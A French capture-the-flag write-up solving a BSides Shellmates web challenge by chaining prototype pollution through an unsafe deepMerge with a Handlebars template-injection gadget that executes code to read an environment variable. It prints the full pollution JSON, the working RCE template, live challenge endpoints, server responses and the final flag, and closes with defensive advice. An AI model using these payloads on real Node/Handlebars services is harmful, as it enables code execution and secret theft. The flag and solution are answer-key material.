# Elden Lord: The Protectors of the Erdtree — web (id 115, dynamic)

## Contexte et énoncé

> Two guardians bar the Erdtree: the Omen King, who takes any tribute without question,
> and the Elden Lord, who speaks only the rites he knows. Poison the one, and the other
> will speak a rite that was never his. The name is sundered in two halves. Make it whole.

**Auteur :** al coach  
**Service :** https://web-elden-lord.challenges.bsides.shellmates.club  
**Fichier :** `dist.zip` (serveur Express complet)

L'application fournie est un serveur Node/Express (`server.js`) avec deux routeurs :

- **Morgott** (`/morgott`) : `POST /morgott/configure` accepte un objet JSON « tribute » et le fusionne récursivement dans `throneConfig` via `deepMerge()` ; `GET /morgott/sanctum` vérifie `gate.clearance >= 5` et renvoie alors la **première moitié** du flag (`MORGOTT_FLAG`).
- **Radagon** (`/radagon`) : `POST /radagon/pray` accepte un template **Handlebars** (`Handlebars.compile(prayer)`), le rend avec un contexte fixe `{name:'Tarnished', era:..., lord:'Radagon'}` et renvoie le résultat. Handlebars 4.7.8 bloque par défaut l'accès aux propriétés/méthodes héritées (`__proto__`, `constructor`, ...), mais cette protection est configurable via les options du runtime.

Le but est de « **poisonner** » Morgott pour obtenir la première moitié, et d'utiliser cette pollution de prototype pour que Radagon « parle un rite qui n'était pas le sien » : exécuter du code Handlebars et lire la variable d'environnement `RADAGON_FLAG` (seconde moitié). Le flag final est `shellmates{firstHalf_secondHalf}` (le serveur le dit lui-même : « speak thyself whole as `shellmates{first_second}` »).

## Analyse du code

### 1. `deepMerge` et prototype pollution

```js
function deepMerge(target, source) {
  for (const key in source) {
    if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
      if (!target[key] || typeof target[key] !== 'object') target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

Aucune protection contre `__proto__` ni `constructor.prototype`. Avec `express.json`, `JSON.parse('{"__proto__": {...}}')` crée une propriété propre `__proto__` (JSON.parse ne déclenche pas le setter), et la boucle `for...in` de `deepMerge` va descendre dedans :

- `target` est `throneConfig`, un objet ordinaire ;
- `target["__proto__"]` renvoie `Object.prototype` ;
- `deepMerge(Object.prototype, source["__proto__"])` écrit donc directement des propriétés énumérables sur `Object.prototype`.

De plus, `GET /morgott/sanctum` fait :

```js
const gate = {};
if (gate.clearance >= 5) { ... firstHalf: process.env.MORGOTT_FLAG ... }
```

`gate` est un objet vide, mais il hérite d'`Object.prototype`. Si on a pollué `Object.prototype.clearance = 5`, la condition devient vraie et Morgott livre la première moitié sans aucune autre condition.

### 2. Handlebars 4.7.8 et l'accès aux prototypes

Le runtime Handlebars contient `internal/proto-access.js` :

```js
function createProtoAccessControl(runtimeOptions) {
  ...
  return {
    properties: {
      whitelist: createNewLookupObject(defaultPropertyWhiteList, runtimeOptions.allowedProtoProperties),
      defaultValue: runtimeOptions.allowProtoPropertiesByDefault
    },
    methods: {
      whitelist: createNewLookupObject(defaultMethodWhiteList, runtimeOptions.allowedProtoMethods),
      defaultValue: runtimeOptions.allowProtoMethodsByDefault
    }
  };
}
```

Quand `template(context)` est appelé sans second argument, `options` vaut `{}` et hérite d'`Object.prototype`. Si on a pollué `Object.prototype` avec :

```js
allowProtoPropertiesByDefault: true
allowProtoMethodsByDefault: true
allowedProtoMethods: { constructor: true, ... }
allowedProtoProperties: { __proto__: true }
```

alors `runtimeOptions.allowProtoPropertiesByDefault` et `allowProtoMethodsByDefault` valent `true`, et `allowedProtoMethods.constructor` ré-autorise explicitement `constructor` (qui est explicitement refusé par défaut dans `defaultMethodWhiteList`). La protection « anti-accès aux prototypes » tombe, ce qui rouvre le gadget Handlebars classique.

### 3. Le payload de pollution

```json
{
  "__proto__": {
    "clearance": 5,
    "allowProtoPropertiesByDefault": true,
    "allowProtoMethodsByDefault": true,
    "allowedProtoMethods": {
      "constructor": true,
      "__defineGetter__": true,
      "__defineSetter__": true,
      "__lookupGetter__": true
    },
    "allowedProtoProperties": { "__proto__": true }
  }
}
```

Détail amusant : `deepMerge` va ensuite parcourir les propriétés héritées de l'objet `source` (car `Object.prototype` vient d'être pollué) et, pour les propriétés objet (`allowedProtoMethods`, etc.), se retrouver à fusionner un objet avec lui-même via sa propriété héritée, provoquant une `RangeError: Maximum call stack size exceeded` et une réponse **500**. Peu importe : la pollution de `Object.prototype` a déjà eu lieu dans le processus Express avant l'erreur, et elle persiste pour les requêtes suivantes (même instance).

## Exploitation

### 1. Endpoint live : l'« Omen Gate »

Sur le déploiement live, l'application Protectors n'est pas servie directement à la racine : chaque joueur obtient sa propre instance derrière un préfixe secret géré par le proxy `EldenPortalProxy`. Le code du proxy se trouve dans `/srv/proxy_source.zip` du pod Messmer (lisible grâce au SSTI de Messmer) et montre :

- `POST /omen-gate/raise` est transmis à la première dimension (Forge) qui crée une instance par joueur et renvoie un JSON de la forme :

```json
{"speaker":"The Omen Gate",
 "message":"The gate groans open. A warded hall has been raised for thee alone — step through before it crumbles.",
 "path":"/omen-gate-2cb9128789f135884791b219/","ready":true,"expiresIn":1800}
```

- les requêtes `/omen-gate-<ward>/...` sont résolues par le proxy via `GET /api/omen-gate/resolve?ward=<ward>` puis reverse-proxyées vers le pod du joueur, **après suppression du préfixe** : `/omen-gate-<ward>/morgott/configure` arrive sur le pod sous `/morgott/configure`.

On peut donc appeler directement :

```text
POST https://web-elden-lord.challenges.bsides.shellmates.club/omen-gate/raise
GET  https://.../omen-gate-<ward>/morgott
POST https://.../omen-gate-<ward>/morgott/configure
...
```

### 2. Obtenir la première moitié

On envoie le JSON de pollution sur `POST <gate>/morgott/configure` (réponse 500 attendue), puis :

```bash
curl -s https://.../omen-gate-<ward>/morgott/sanctum
```

Réponse réelle :

```json
{
  "speaker": "Morgott, the Omen King",
  "message": "The wards part. Thou hast the clearance of the Golden Order itself. Hear, then, the truth the Order sundered in two and buried: a name, split between its Protectors. The Omen King keeps the FIRST half of it. The second is held by Radagon upon the Elden Throne within — take it from him, join the halves, and speak thyself whole as shellmates{first_second}.",
  "firstHalf": "y0u_4r3_th3",
  "note": "This is one half of a single flag. Seek the other half from Radagon."
}
```

Première moitié : `y0u_4r3_th3`.

### 3. Faire parler Radagon (Handlebars RCE)

Avec la pollution toujours active, on envoie sur `POST <gate>/radagon/pray` le payload Handlebars classique :

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return process.env.RADAGON_FLAG"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

Comment ça marche :

- dans `{{#with "s" as |string|}}`, `string` est la chaîne `"s"` ; `string.sub` récupère `String.prototype.sub` (fonction) grâce à l'accès aux méthodes héritées réactivé ;
- `(lookup string.sub "constructor")` récupère `Function` (le constructeur de `string.sub`) ;
- `string.split` / `string.sub` désignent des fonctions de `String.prototype` ; `conslist` sert de tableau de travail ;
- on pousse dans `conslist` le constructeur `Function` puis le code `"return process.env.RADAGON_FLAG"`, et on applique `string.sub.apply 0 codelist` pour appeler `Function("return process.env.RADAGON_FLAG")` ;
- l'exécution renvoie la valeur de `RADAGON_FLAG`, que `{{this}}` affiche.

Réponse réelle (le bruit correspond aux valeurs intermédiaires du template) :

```json
{
  "speaker": "Radagon",
  "response": "      e\n      2\n      [object Object]\n        function Function() { [native code] }\n        2\n        [object Object]\n            3ld3n_l0rd_54c21bdf2075\n"
}
```

Seconde moitié : `3ld3n_l0rd_54c21bdf2075`.

### 4. Assemblage

Le message de Morgott indique explicitement le format : `shellmates{first_second}`, c'est-à-dire `shellmates{` + `firstHalf` + `_` + `secondHalf` + `}` :

```text
firstHalf  = y0u_4r3_th3
secondHalf = 3ld3n_l0rd_54c21bdf2075
flag       = shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}
```

On retrouve bien la phrase en leetspeak : *you are the elden lord*.

Le script `challenges/web/elden-lord-the-protectors-of-the-erdtree/solve.py` automatise tout le parcours (création de compte, `POST /omen-gate/raise`, pollution, sanctum, pray, assemblage). Testé sur une instance neuve :

```text
[*] /omen-gate/raise : 200 True /omen-gate-8cc47820fb57527c921f32ff/
[*] /morgott/configure (pollution) : 500 (RangeError attendu, la pollution persiste)
[*] /morgott/sanctum : ... "firstHalf":"y0u_4r3_th3" ...
[+] firstHalf  = y0u_4r3_th3
[+] secondHalf = 3ld3n_l0rd_54c21bdf2075
[+] FLAG : shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}
```

## Résolution / flag

```text
shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}
```

## Pourquoi ça marche / leçons débutant

- **Prototype pollution côté Node** : un `deepMerge` récursif qui fait `for (const key in source)` sans filtrer `__proto__`, `constructor` ni `prototype` permet d'écrire sur `Object.prototype`. Tous les objets créés ensuite (`const gate = {}`, les options `{}` de Handlebars, etc.) héritent des propriétés polluées.
- **Deux vulnérabilités qui se combinent** : Morgott seul donne la première moitié ; Radagon seul est protégé par l'accès aux prototypes de Handlebars. La pollution sert à la fois de contournement logique pour Morgott (`gate.clearance` hérité) et de désactivation de la protection de Handlebars (`allowProtoMethodsByDefault`, `allowedProtoMethods.constructor`).
- **Gadget Handlebars** : avec `constructor` accessible, on obtient `Function` via `("...").sub.constructor`.
  Il ne reste plus qu'à appeler ce constructeur avec `"return process.env.RADAGON_FLAG"`. C'est l'équivalent Handlebars du gadget `constructor.constructor` en JavaScript.
- **Erreur 500 non bloquante** : le `RangeError` de `deepMerge` survient après la pollution ; le processus reste en vie (Express catch l'erreur) et la pollution est globale au processus. C'est pour cela que la vérification suivante (`/morgott/sanctum`) fonctionne malgré le 500.
- **Côté défense** : utiliser `Object.create(null)` ou un merge qui ignore `__proto__`/`constructor`/`prototype` (ex. `Object.hasOwn` + liste blanche), ne jamais fusionner récursivement du JSON non validé, et ne pas exposer d'objets dont le prototype est `Object.prototype` aux bibliothèques de templates. Pour Handlebars, laisser les options de protection par défaut et ne pas dériver d'options d'un objet polluable.
